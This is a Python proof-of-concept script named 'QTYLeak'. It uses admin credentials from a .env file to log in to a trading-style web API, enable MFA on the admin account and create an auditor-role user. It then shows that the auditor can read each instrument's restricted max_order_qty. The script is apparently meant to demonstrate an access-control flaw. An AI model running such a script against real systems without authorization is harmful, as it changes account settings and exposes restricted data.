# === IMPORTS === #

import os
import sys
import time
import pyotp
import requests
from pwn import log
from dotenv import load_dotenv, unset_key, set_key

# === VARIABLES === #

SECRETS = load_dotenv()

# Load env variables to local variables

URL = os.getenv("IP")
ADMIN_MAIL = os.getenv("ADMIN_MAIL")
ADMIN_PASS = os.getenv("ADMIN_PASS")

# === FUNCTIONS === #


def print_banner():
    print("""
\033[33m  ██████╗ ████████╗██╗   ██╗\033[31m██╗     ███████╗ █████╗ ██╗  ██╗\033[0m
\033[33m ██╔═══██╗╚══██╔══╝╚██╗ ██╔╝\033[31m██║     ██╔════╝██╔══██╗██║ ██╔╝\033[0m
\033[33m ██║   ██║   ██║    ╚████╔╝ \033[31m██║     █████╗  ███████║█████╔╝ \033[0m
\033[33m ██║▄▄ ██║   ██║     ╚██╔╝  \033[31m██║     ██╔══╝  ██╔══██║██╔═██╗ \033[0m
\033[33m ╚██████╔╝   ██║      ██║   \033[31m███████╗███████╗██║  ██║██║  ██╗\033[0m
\033[33m  ╚══▀▀═╝    ╚═╝      ╚═╝   \033[31m╚══════╝╚══════╝╚═╝  ╚═╝╚═╝  ╚═╝\033[0m

                \033[95mdesigned by foxploit\033[0m
  """)


def admin_login():
    tokens = []
    admin_progress = log.progress("Trying login on admin account")
    time.sleep(1)
    admin_session = requests.Session()
    r = admin_session.post(
        f"http://{URL}:8080/api/login",
        json={"email": f"{ADMIN_MAIL}", "password": f"{ADMIN_PASS}"},
    )
    if r.status_code == 200:
        csrf = admin_session.cookies.get("gtx_csrf")
        jwt = admin_session.cookies.get("gtx_session")
        if csrf != None and jwt != None:
            tokens.append(jwt)
            tokens.append(csrf)
            admin_progress.success("\033[92mAdmin Tokens were obtained\033[0m")
        else:
            admin_progress.failure("No Tokens were obtained")
            sys.exit(1)
    else:
        if "MFA_REQUIRED" in r.text:
            TOTP_CODE = os.getenv("TOTP_CODE")
            r = admin_session.post(
                f"http://{URL}:8080/api/login",
                json={
                    "email": f"{ADMIN_MAIL}",
                    "password": f"{ADMIN_PASS}",
                    "totp_code": f"{pyotp.TOTP(TOTP_CODE).now()}",
                },
            )  # type: ignore
            if r.status_code == 200:
                csrf = admin_session.cookies.get("gtx_csrf")
                jwt = admin_session.cookies.get("gtx_session")
                if csrf != None and jwt != None:
                    tokens.append(jwt)
                    tokens.append(csrf)
                    admin_progress.success("\033[92mAdmin Tokens were obtained\033[0m")
                else:
                    admin_progress.failure("No Tokens were obtained")
                    sys.exit(1)
            else:
                admin_progress.failure("Login on admin account failed")
                sys.exit(1)
        else:
            admin_progress.failure("Login on admin account failed")
            sys.exit(1)
    return admin_session, tokens


def create_test_user(admin_session, tokens):
    create_process = log.progress("Creating Auditor Role user")
    time.sleep(1)
    if os.getenv("TOTP") != "True":
        totp_r = admin_session.post(
            f"http://{URL}:8080/api/mfa/setup",
            json={},
            headers={"X-CSRF-Token": f"{tokens[1]}"},
        )
        data = totp_r.json()
        secret = data["secret"]
        set_key("QTYLeak/.env", "TOTP", f"True")
        os.environ["TOTP"] = "True"
        set_key("QTYLeak/.env", "TOTP_CODE", f"{secret}")
        os.environ["TOTP_CODE"] = secret
        code = pyotp.TOTP(secret).now()  # type: ignore
        admin_session.post(
            f"http://{URL}:8080/api/mfa/enable",
            json={"code": f"{code}"},
            headers={"X-CSRF-Token": f"{tokens[1]}"},
        )
        admin_session, tokens = admin_login()

    def check_user_status():
        is_user_created = False
        user_cr = admin_session.get(
            f"http://{URL}:8080/api/users", headers={"X-CSRF-Token": f"{tokens[1]}"}
        )
        data = user_cr.json()
        for user in data:
            if user["email"] == "qtyleak@qtyleak.com":
                is_user_created = True
                create_process.success(
                    "\033[92mUser QTYLeak was created successfully\033[0m"
                )
                break
        return is_user_created

    if check_user_status() != True:
        admin_session.post(
            f"http://{URL}:8080/api/users",
            json={
                "display_name": "QTYLeak",
                "email": "QTYLeak@QTYLeak.com",
                "password": f"{ADMIN_PASS}",
                "role": "auditor",
            },
            headers={"X-CSRF-Token": f"{tokens[1]}"},
        )
        if check_user_status() != True:
            create_process.failure("Auditor Role user was not created")
            sys.exit(1)


def QTY_Leak():
    qty = log.progress("Running QTYLeak Full PoC")
    qty_session = requests.Session()
    qty_session.post(
        f"http://{URL}:8080/api/login",
        json={"email": "qtyleak@qtyleak.com", "password": f"{ADMIN_PASS}"},
    )
    qtys = qty_session.get(f"http://{URL}:8080/api/instruments")
    if qtys.status_code == 200:
        for info in qtys.json():
            log.info(
                f"QTY Info for {info['symbol']} -> \033[92m{info['max_order_qty']}\033[0m"
            )
            log.success("QTYLeak was successfullly executed.")
    else:
        qty.failure(f"\033[92mQTYLeak failed -> Status Code: {qtys.status_code}\033[0m")


if __name__ == "__main__":
    try:
        print_banner()
        admin_session, tokens = admin_login()
        create_test_user(admin_session, tokens)
        QTY_Leak()
    except (KeyError, TypeError):
        log.failure(
            "Previous .env key are present on .env file, the programm will proceed to clean them"
        )
        for k in ("TOTP", "TOTP_CODE"):
            unset_key("QTYLeak/.env", k)
            os.environ.pop(k, None)
        time.sleep(1)
        SECRETS = load_dotenv()
        time.sleep(1)
        admin_session, tokens = admin_login()
        create_test_user(admin_session, tokens)
        QTY_Leak()
